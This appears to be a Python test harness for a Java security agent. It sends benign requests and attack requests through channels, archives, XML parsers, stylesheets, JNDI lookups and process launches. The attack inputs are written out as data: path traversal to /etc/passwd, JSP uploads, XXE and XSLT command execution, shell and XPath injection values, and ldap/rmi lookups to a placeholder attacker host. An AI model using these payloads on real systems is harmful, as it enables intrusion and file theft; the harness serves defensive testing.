"""Take the ways into the platform that the rule cases do not take, with ordinary requests and with attacks.

The rule cases read a file with FileInputStream; a program may open a channel, walk a tree, unpack an archive, start a
pipeline, search a directory or read a stylesheet. Each has a hook that has to be there on this version of Java.
"""
import argparse
from dataclasses import replace
import io
import os
from pathlib import Path
import sys
import tempfile
import zipfile

COMMON = Path(__file__).resolve().parent.parent / "common"
sys.path.insert(0, str(COMMON))
from operations import Case, check, compile_java  # noqa: E402

WINDOWS = os.name == "nt"
CLIMB = "../" * 16
PRIVATE, PRIVATE_SHOWS = ("Windows/win.ini", "16-bit app") if WINDOWS else ("etc/passwd", "root:")  # in the first line of each
PRIVATE_DIRECTORY, DIRECTORY_SHOWS = ("Windows", "win.ini") if WINDOWS else ("etc", "passwd")
PAGE = "<% out.print(6 * 7); %>"
WIDE = "\uff4c\uff4f\uff43\uff41\uff4c\uff48\uff4f\uff53\uff54"  # localhost in the letters of a Chinese keyboard


def archive(entry: str) -> bytes:
    made = io.BytesIO()
    with zipfile.ZipFile(made, "w") as file:
        file.writestr(entry, "text")
    return made.getvalue()


FILES = {
    "data/report.txt": b"weekly report\n",
    "data/plan.txt": b"plan\n",
    "data/shop.xml": b'<!DOCTYPE shop SYSTEM "shop.dtd"><shop name="Corner"/>',
    "data/shop.dtd": b'<!ENTITY % more SYSTEM "more.dtd"> %more; <!ELEMENT shop EMPTY>',
    "data/more.dtd": b'<!ATTLIST shop name CDATA #REQUIRED currency CDATA "JPY">',
    "data/people.xml": b"<people><person><name>Ann</name><phone>12</phone></person><person><name>Bob</name><phone>34</phone></person></people>",
    "data/old.zip": archive("docs/a.txt"),
    "data/keys/libnss3.so": b"not a library",
    "app/index.html": b"<p>shop</p>\n",
    "app/uploads/picture.png": b"\x89PNG <% out.print(6 * 7); %>",
    "app/uploads/old/a.txt": b"a",
    "app/uploads/old/b.txt": b"b",
}


def entity(address: str) -> bytes:
    return f'<!DOCTYPE order [<!ENTITY more SYSTEM "{address}">]><order>&more;</order>'.encode()


def stylesheet(value: str, more: str = "") -> bytes:
    return (f'<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" {more}><xsl:output method="text"/>'
            f'<xsl:template match="/"><xsl:value-of select="{value}"/></xsl:template></xsl:stylesheet>').encode()


def schema(more: str) -> bytes:
    return f'<xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema">{more}<xs:element name="order" type="xs:string"/></xs:schema>'.encode()


PRIVATE_URL = "file:///" + ("C:/" if WINDOWS else "") + PRIVATE
READS = [case for way in ("RandomAccessFile", "FileChannel", "byte channel", "asynchronous channel", "lines", "copy out") for case in (
    Case(f"read a report with {way}", f"read/{way}", {"name": "report.txt"}),
    Case(f"read a private file with {way}", f"read/{way}", {"name": CLIMB + PRIVATE}, "read_private", PRIVATE_SHOWS))]
WRITES = [case for way in ("RandomAccessFile", "FileChannel", "asynchronous channel", "copy in") for case in (
    Case(f"upload a note with {way}", f"write/{way}", {"name": f"{way}.txt", "text": "see <% page %>"}),
    Case(f"upload a page with {way}", f"write/{way}", {"name": "page.jsp", "text": PAGE}, "write_runnable"))]
RELATIVE = [Case("upload a note below an open directory", "write/open directory", {"name": "open directory.txt", "text": "see <% page %>"}, windows=False),
            Case("upload a page below an open directory", "write/open directory", {"name": "page.jsp", "text": PAGE}, "write_runnable", windows=False)]
COPIES = [case for way in ("copy a file", "transfer a file") for case in (
    Case(f"{way} to a picture", f"write/{way}", {"name": f"{way}.png"}),
    Case(f"{way} to a page", f"write/{way}", {"name": "page.jsp"}, "write_runnable"))]
TITLES = [case for way in ("FileWriter", "RandomAccessFile", "RandomAccessFile as text", "FileChannel", "FileChannel at a place",
                          "FileChannel with several buffers") for case in (
    Case(f"title in a page with {way}", f"title/{way}", {"title": f"Corner shop & {way}"}),
    Case(f"code in a page with {way}", f"title/{way}", {"title": PAGE}, "write_code", "done written"))]
TITLES += [Case("title in a page with asynchronous channel", "title/asynchronous channel", {"title": "Corner shop & asynchronous channel"}),
           Case("code in a page with asynchronous channel", "title/asynchronous channel", {"title": PAGE}, "write_code", "done written", java=(25, 99), windows=False)]
LISTS = [case for way, windows in (("file system", None), ("open directory", False)) for case in (
    Case(f"list an upload with the {way}", f"list/{way}", {"name": "old"}, windows=windows),
    Case(f"list a private directory with the {way}", f"list/{way}", {"name": CLIMB + PRIVATE_DIRECTORY}, "read_elsewhere", DIRECTORY_SHOWS, windows=windows))]
CHANGES = [case for way, start, windows in (("copy", "picture", None), ("move", "copy", None), ("link", "move", None), ("symbolic link", "move", False),
                                            ("move in an open directory", "link", False)) for case in (
    Case(f"{way}: a picture", f"change/{way}", {"from": f"{start}.png", "name": f"{way}.png"}, windows=windows),
    Case(f"{way}: a page out of a picture", f"change/{way}", {"from": "picture.png", "name": "page.jsp"}, "write_runnable", windows=windows))]
DELETES = [case for way, note, windows in (("file system", "RandomAccessFile", None), ("file system, if it exists", "FileChannel", None),
                                           ("open directory", "asynchronous channel", False)) for case in (
    Case(f"delete an upload with the {way}", f"delete/{way}", {"name": f"{note}.txt"}, windows=windows),
    Case(f"delete a page of the shop with the {way}", f"delete/{way}", {"name": "../index.html"}, "write_elsewhere", windows=windows))]
DELETES += [Case("delete an empty directory in an open directory", "delete/directory in an open directory", {"name": "empty"}, windows=False),
            Case("delete an empty directory of the data in an open directory", "delete/directory in an open directory", {"name": "../../data/empty"},
                 "write_elsewhere", "done deleted", windows=False)]
LOOKUPS = [case for way in ("link", "bind", "search", "list") for case in (
    Case(f"{way} of an outside directory", f"look up/{way}", {"name": "ldap://{attacker}/o=shop"}, "load_code"),)]


def at_the_end_of_the_stack(case: Case) -> Case:
    """The same, again and again from where the stack ends, with a little more room each time."""
    return replace(case, name=f"{case.name}, at the end of the stack", operation="at the end of the stack", values={**case.values, "what": case.operation})


# The first requests of all. What nobody has used yet gets its values there, and a class that fails to get them never works again.
# On Windows that happens to one of Java's own (sun.nio.fs.WindowsPath$1), also without the agent, and then no file can be opened.
FIRST = [at_the_end_of_the_stack(case) for case in (
    Case("open a private file as an archive", "read/archive", {"name": CLIMB + PRIVATE}, "read_private", "ZipException"),
    Case("list a private directory with the file system", "list/file system", {"name": CLIMB + PRIVATE_DIRECTORY}, "read_elsewhere", DIRECTORY_SHOWS, windows=False))]
# No channel is read here: where the stack ends, Java loses track of the buffers that a thread keeps for them, and Tomcat cannot answer.
LAST = [at_the_end_of_the_stack(case) for case in (
    Case("read a report", "read/RandomAccessFile", {"name": "report.txt"}),
    Case("read a private file", "read/RandomAccessFile", {"name": CLIMB + PRIVATE}, "read_private", PRIVATE_SHOWS),
    Case("read a private URL", "read/URL", {"url": PRIVATE_URL}, "read_private", PRIVATE_SHOWS),
    Case("upload a page", "write/RandomAccessFile", {"name": "page.jsp", "text": PAGE}, "write_runnable"),
    Case("make a page", "make a file", {"name": "page.jsp"}, "write_runnable"),
    Case("delete a page of the shop", "delete if it exists", {"name": "../index.html"}, "write_elsewhere"),
    Case("command of its own", "run/one text", {"command": "touch pwned"}, "start_program", windows=False),
    Case("load an uploaded library", "load a library", {"name": "data/report.txt"}, "load_code", "UnsatisfiedLinkError"))]
PARSERS = [case for way in ("SAX", "StAX") for case in (
    Case(f"document with {way}", f"parse/{way}", body=b'<!DOCTYPE order [<!ENTITY shop "corner shop">]><order>&shop; 12</order>'),
    Case(f"private file in a document with {way}", f"parse/{way}", rule="read_private", shows=PRIVATE_SHOWS, body=entity(PRIVATE_URL)))]

CASES = [
    *FIRST,
    *READS,
    Case("read an archive", "read/archive", {"name": "old.zip"}),
    Case("open a private file as an archive", "read/archive", {"name": CLIMB + PRIVATE}, "read_private", "ZipException"),
    Case("read an own URL", "read/own URL", {"name": "report.txt"}),
    Case("climb out of an own URL", "read/own URL", {"name": CLIMB + PRIVATE}, "read_private", PRIVATE_SHOWS),
    Case("read a private URL", "read/URL", {"url": PRIVATE_URL}, "read_private", PRIVATE_SHOWS),
    # Java 8 reads its tables of letters when the first one outside ASCII comes, which is here. The address must not get lost over that.
    Case("read a URL in wide letters", "read/URL in plain letters", {"url": f"http://{WIDE}:1/"}, "connect_inside", "ConnectException"),
    Case("read out of an archive elsewhere", "read/URL", {"url": "jar:http://{attacker}/a.jar!/a"}, "connect_inside"),
    Case("walk own files", "walk", {"name": "."}),
    Case("walk a private directory", "walk", {"name": CLIMB + PRIVATE_DIRECTORY}, "read_elsewhere", DIRECTORY_SHOWS),
    *LISTS,

    *WRITES, *RELATIVE, *COPIES, *TITLES, *CHANGES, *DELETES,
    Case("copy a private file to the uploads", "change/copy", {"from": CLIMB + PRIVATE, "name": "private.png"}, "read_private"),
    Case("link to a page of the shop from the uploads", "change/link", {"from": "../index.html", "name": "shop.png"}, "read_elsewhere"),
    Case("link to a private file from the uploads", "change/symbolic link", {"from": CLIMB + PRIVATE, "name": "private.png"}, "read_private", windows=False),
    Case("move a page of the shop away", "change/move", {"from": "../index.html", "name": "page.png"}, "write_elsewhere"),
    Case("move a page of the shop away in an open directory", "change/move in an open directory", {"from": "../index.html", "name": "page.png"},
         "write_elsewhere", windows=False),
    Case("read an upload that is then gone", "read/once", {"name": "copy a file.png"}),
    Case("read a page of the shop that is then gone", "read/once", {"name": "../index.html"}, "read_elsewhere"),
    Case("make a note", "make a file", {"name": "note.txt"}),
    Case("make a page", "make a file", {"name": "page.jsp"}, "write_runnable"),
    # Whoever wants to see what the program has in its memory comes from outside here, and nobody has let him in.
    Case("dump the memory", "dump the memory", {"name": "shop.hprof"}, "read_memory", "done dumped"),
    Case("dump the memory where everybody can read it", "dump the memory", {"name": "../app/shop.hprof"}, "read_memory", "done dumped"),
    Case("page in an archive", "write/member of an archive", {"name": "page.jsp", "text": PAGE}),
    Case("stream of a page", "write/RandomAccessFile", {"name": "page.jsp::$DATA", "text": PAGE}, "write_runnable", windows=True),
    Case("delete an upload", "delete if it exists", {"name": "copy in.txt"}),
    Case("delete a page of the shop", "delete if it exists", {"name": "../index.html"}, "write_elsewhere"),
    Case("delete an uploaded directory", "delete an uploaded directory", {"name": "old"}),
    Case("delete the data", "delete an uploaded directory", {"name": "../../data"}, "read_elsewhere"),
    Case("unpack an archive", "unpack with ZipFile", body=archive("docs/a.txt")),
    Case("unpack out of the directory", "unpack with ZipFile", body=archive("../../app/a.txt"), rule="write_elsewhere"),

    Case("data that looks like a script", "run/argument of a script", {"word": "a; b $(c) `d` | e"}, windows=False),
    Case("word in a pipeline", "run/pipeline", {"word": "hello"}, java=(9, 99), windows=False),
    Case("command in a pipeline", "run/pipeline", {"word": "hello; id"}, "command_grammar", "uid=", java=(9, 99), windows=False),
    Case("command of its own", "run/one text", {"command": "touch pwned"}, "start_program", windows=False),
    Case("word for cmd", "run/Windows", {"word": "hello"}, windows=True),
    Case("command for cmd", "run/Windows", {"word": "hello & echo x> pwned"}, "command_grammar", windows=True),

    *LOOKUPS,
    Case("list of an outside registry", "look up/list", {"name": "rmi://{attacker}/"}, "load_code"),
    # The agent asks the program's own settings something that they refuse to say. The program must not hear of it.
    Case("directory with settings of its own", "look up/own directory"),
    Case("load an uploaded library", "load a library", {"name": "data/report.txt"}, "load_code", "UnsatisfiedLinkError"),
    Case("call a library", "call a library", {"function": "cos"}, java=(21, 99), windows=False),
    Case("call an uploaded library", "call a library", {"function": "cos", "name": "data/report.txt"}, "load_code", "Cannot open library",
         java=(21, 99), windows=False),
    Case("open a store of keys", "open a store of keys", {"setting": "library"}, windows=False),
    Case("open an uploaded store of keys", "open a store of keys", {"setting": "library", "name": "data/report.txt"}, "load_code", "file too short",
         windows=False),
    Case("open an uploaded store of keys with NSS", "open a store of keys", {"setting": "nssDbMode = noDb\\nnssLibraryDirectory", "name": "data/keys"},
         "load_code", "file too short", windows=False),

    Case("ask a document", "ask a document", {"name": "Ann"}, java=(9, 99)),
    Case("question of its own to a document", "ask a document", {"name": "x' or '1'='1"}, "query_grammar", "done 12", java=(9, 99)),
    Case("ask a document by itself", "ask a document by itself", {"name": "Ann"}, java=(8, 8)),
    Case("question of its own to a document by itself", "ask a document by itself", {"name": "x' or '1'='1"}, "query_grammar", "done 12", java=(8, 8)),
    Case("calculate", "calculate", {"count": "3"}, java=(8, 14)),
    Case("calculate with a script", "calculate", {"count": "3; java.lang.System.getenv('PATH')"}, "write_code", "bin", java=(8, 14)),

    Case("own settings", "parse/own settings", {"setting": "currency"}),
    *PARSERS,
    Case("own stylesheet", "parse/stylesheet", body=stylesheet("/order/price * 2")),
    Case("private file in a stylesheet", "parse/stylesheet", rule="read_private", shows=PRIVATE_SHOWS,
         body=b'<!DOCTYPE a [<!ENTITY more SYSTEM "' + PRIVATE_URL.encode() + b'">]>' + stylesheet("/").replace(b"<xsl:value-of", b"&more;<xsl:value-of")),
    Case("document from a stylesheet", "parse/stylesheet", rule="connect_inside", body=stylesheet("document('http://{attacker}/a.xml')")),
    Case("command in a stylesheet", "parse/stylesheet", rule="start_program", java=(8, 23), windows=False,
         body=stylesheet("rt:exec(rt:getRuntime(), 'touch pwned')", 'xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"')),
    Case("schema", "parse/schema", body=schema("")),
    Case("schema elsewhere", "parse/schema", rule="connect_inside", body=schema('<xs:include schemaLocation="http://{attacker}/a.xsd"/>')),
    Case("document with XPath", "parse/XPath", body=b"<order><price>12</price></order>"),
    Case("private file in a document with XPath", "parse/XPath", rule="read_private", shows=PRIVATE_SHOWS,
         body=entity(PRIVATE_URL).replace(b"<order>", b"<order><price>").replace(b"</order>", b"</price></order>")),
    *LAST,
]


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("agent", type=Path)
    parser.add_argument("--server", type=Path, required=True, help="directory with the libraries of Tomcat 9")
    args = parser.parse_args()
    libraries = str(args.server.resolve(strict=True) / "*")
    with tempfile.TemporaryDirectory(prefix="platform-") as tmp:
        work = Path(tmp).resolve()
        classes = work / "classes"
        compile_java([COMMON / "OperationServer.java", Path(__file__).with_name("Platform.java")], libraries, classes)
        # With little room for each thread it does not take long to get to the end of it.
        check(CASES, ["-Xss512k", "-cp", os.pathsep.join((str(classes), libraries)), "Platform"], args.agent.resolve(strict=True), work, FILES)


if __name__ == "__main__":
    main()
